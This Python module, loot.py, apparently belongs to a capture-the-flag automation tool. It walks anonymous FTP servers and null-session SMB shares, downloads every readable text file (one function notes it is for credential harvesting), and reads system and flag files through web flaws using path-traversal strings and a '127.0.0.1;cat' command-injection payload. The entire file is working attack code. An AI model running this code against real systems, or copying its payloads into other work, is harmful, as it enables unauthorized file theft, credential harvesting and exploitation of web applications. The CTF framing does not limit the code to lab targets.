"""
loot.py — auto-grab a flag on the EASY wins (open/misconfigured access):

  FTP (21)       anonymous login -> walk -> read text files -> search
  SMB (139/445)  null session    -> list shares -> pull files -> search
  web LFI / cmd  read common flag paths through a CONFIRMED web vuln

Does NOT crack creds, pop shells, or privesc. Best-effort; never fatal.
Needs `smbclient` for SMB.
"""
from __future__ import annotations

import glob
import io
import os
import subprocess
import tempfile
from ftplib import FTP, error_perm
from urllib.parse import quote

from . import config, ui
from .net import get


_BINARY_EXT = (".jpg", ".jpeg", ".png", ".gif", ".bmp", ".ico", ".pdf", ".zip",
               ".gz", ".tar", ".7z", ".rar", ".exe", ".dll", ".bin", ".so",
               ".mp3", ".mp4", ".avi", ".iso", ".jar", ".class", ".pyc", ".woff")


def _texty(name: str, raw: bytes):
    """Return decoded text if the file looks textual, else None (skip binaries)."""
    if name.lower().endswith(_BINARY_EXT):
        return None
    if b"\x00" in raw[:4096]:                   # null bytes => binary
        return None
    return raw.decode("utf-8", "replace")


def _hits(label: str, text: str):
    return [(label, m) for m in set(config.FLAG_RE.findall(text or ""))]


def ftp_anon(host: str, timeout: int = 8):
    found = []
    try:
        ftp = FTP()
        ftp.connect(host, 21, timeout=timeout)
        ftp.login()                            # anonymous
    except Exception as e:                      # noqa: BLE001
        return [("ftp", f"no anonymous access ({e.__class__.__name__})")]
    found.append(("ftp", "anonymous login OK"))

    files = []

    def walk(path="", depth=0):
        if depth > 3:
            return
        try:
            items = ftp.nlst(path)
        except Exception:                       # noqa: BLE001
            return
        for it in items:
            name = it.split("/")[-1]
            if name in (".", ".."):
                continue
            full = (path + "/" + name) if path else name
            try:
                cur = ftp.pwd()
                ftp.cwd("/" + full.lstrip("/"))
                ftp.cwd(cur)
                walk(full, depth + 1)
            except (error_perm, Exception):     # noqa: BLE001
                files.append(full)

    walk()
    for f in files[:60]:
        buf = io.BytesIO()
        try:
            ftp.retrbinary(f"RETR /{f.lstrip('/')}", buf.write)
            text = _texty(f, buf.getvalue()[:200000])
            if text is None:
                continue                         # skip binary (images, archives)
            found += _hits(f"ftp:/{f}", text)
            if f.lower().endswith(("user.txt", "root.txt")) and text.strip():
                found.append((f"ftp:/{f}", text.strip()[:100]))
        except Exception:                       # noqa: BLE001
            pass
    try:
        ftp.quit()
    except Exception:                           # noqa: BLE001
        pass
    return found


def ftp_texts(host: str, timeout: int = 8):
    """Return [(name, text)] of readable text files over anonymous FTP (for cred harvest)."""
    texts = []
    try:
        ftp = FTP(); ftp.connect(host, 21, timeout=timeout); ftp.login()
    except Exception:                           # noqa: BLE001
        return texts
    files = []

    def walk(path="", depth=0):
        if depth > 3:
            return
        try:
            items = ftp.nlst(path)
        except Exception:                       # noqa: BLE001
            return
        for it in items:
            name = it.split("/")[-1]
            if name in (".", ".."):
                continue
            full = (path + "/" + name) if path else name
            try:
                cur = ftp.pwd(); ftp.cwd("/" + full.lstrip("/")); ftp.cwd(cur)
                walk(full, depth + 1)
            except Exception:                   # noqa: BLE001
                files.append(full)

    walk()
    for f in files[:60]:
        buf = io.BytesIO()
        try:
            ftp.retrbinary(f"RETR /{f.lstrip('/')}", buf.write)
            t = _texty(f, buf.getvalue()[:200000])
            if t:
                texts.append((f, t))
        except Exception:                       # noqa: BLE001
            pass
    try:
        ftp.quit()
    except Exception:                           # noqa: BLE001
        pass
    return texts


def smb_texts(host: str, timeout: int = 30):
    """Return [(name, text)] of readable text files from null-session SMB shares."""
    import re
    texts = []
    try:
        r = subprocess.run(["smbclient", "-N", "-g", "-L", f"//{host}"],
                           capture_output=True, text=True, timeout=timeout)
    except Exception:                           # noqa: BLE001
        return texts
    for sh in re.findall(r"Disk\|([^|]+)\|", r.stdout):
        if sh.lower() in ("print$", "ipc$"):
            continue
        d = tempfile.mkdtemp(prefix="loot_smb_")
        try:
            subprocess.run(["smbclient", f"//{host}/{sh}", "-N", "-c",
                            f"lcd {d}; recurse ON; prompt OFF; mget *"],
                           capture_output=True, text=True, timeout=timeout)
        except Exception:                       # noqa: BLE001
            continue
        for fp in glob.glob(d + "/**/*", recursive=True):
            if os.path.isfile(fp) and os.path.getsize(fp) < 300000:
                try:
                    t = _texty(os.path.basename(fp), open(fp, "rb").read())
                    if t:
                        texts.append((f"{sh}/{os.path.basename(fp)}", t))
                except Exception:               # noqa: BLE001
                    pass
    return texts


def smb_null(host: str, timeout: int = 30):
    found = []
    try:
        r = subprocess.run(["smbclient", "-N", "-g", "-L", f"//{host}"],
                           capture_output=True, text=True, timeout=timeout)
    except FileNotFoundError:
        return [("smb", "smbclient not installed — sudo apt install -y smbclient")]
    except Exception as e:                      # noqa: BLE001
        return [("smb", f"share list failed ({e.__class__.__name__})")]

    import re
    shares = re.findall(r"Disk\|([^|]+)\|", r.stdout)
    found.append(("smb", f"shares: {shares or 'none / no null access'}"))
    for sh in shares:
        if sh.lower() in ("print$", "ipc$"):
            continue
        d = tempfile.mkdtemp(prefix="loot_smb_")
        try:
            subprocess.run(
                ["smbclient", f"//{host}/{sh}", "-N", "-c",
                 f"lcd {d}; recurse ON; prompt OFF; mget *"],
                capture_output=True, text=True, timeout=timeout)
        except Exception:                       # noqa: BLE001
            continue
        for fp in glob.glob(d + "/**/*", recursive=True):
            if os.path.isfile(fp) and os.path.getsize(fp) < 300000:
                try:
                    raw = open(fp, "rb").read()
                except Exception:               # noqa: BLE001
                    continue
                text = _texty(os.path.basename(fp), raw)
                name = os.path.basename(fp)
                if text is None:
                    found.append((f"smb:{sh}/{name}", "(binary file downloaded — open manually)"))
                    continue
                found += _hits(f"smb:{sh}/{name}", text)
    return found


def web_files(hit, timeout: int = 8):
    """Read flag paths through a confirmed LFI / command-injection WebHit."""
    found = []
    base = hit.base.rstrip("/")
    for target in config.FLAG_PATHS:
        if hit.cls in ("lfi", "path_trav"):
            payload = "../../../../../../.." + target
        elif hit.cls == "cmd_inject":
            payload = f"127.0.0.1;cat {target}"
        else:
            return found
        body = get(f"{base}{hit.path}?{hit.param}={quote(payload)}", timeout)
        found += _hits(f"{hit.cls}:{target}", body)
    return found


def report(found):
    if not found:
        print(ui.dim("  loot: nothing readable (no anonymous/null access, or no flag exposed)."))
        return
    for label, val in found:
        # highlight real flags; dim status/info lines
        is_flag = ("{" in str(val)) or len(str(val)) == 32 and all(c in "0123456789abcdefABCDEF" for c in str(val))
        line = f"  [LOOT] {label}: {val}"
        print(ui.green(line) if is_flag else ui.dim(line))
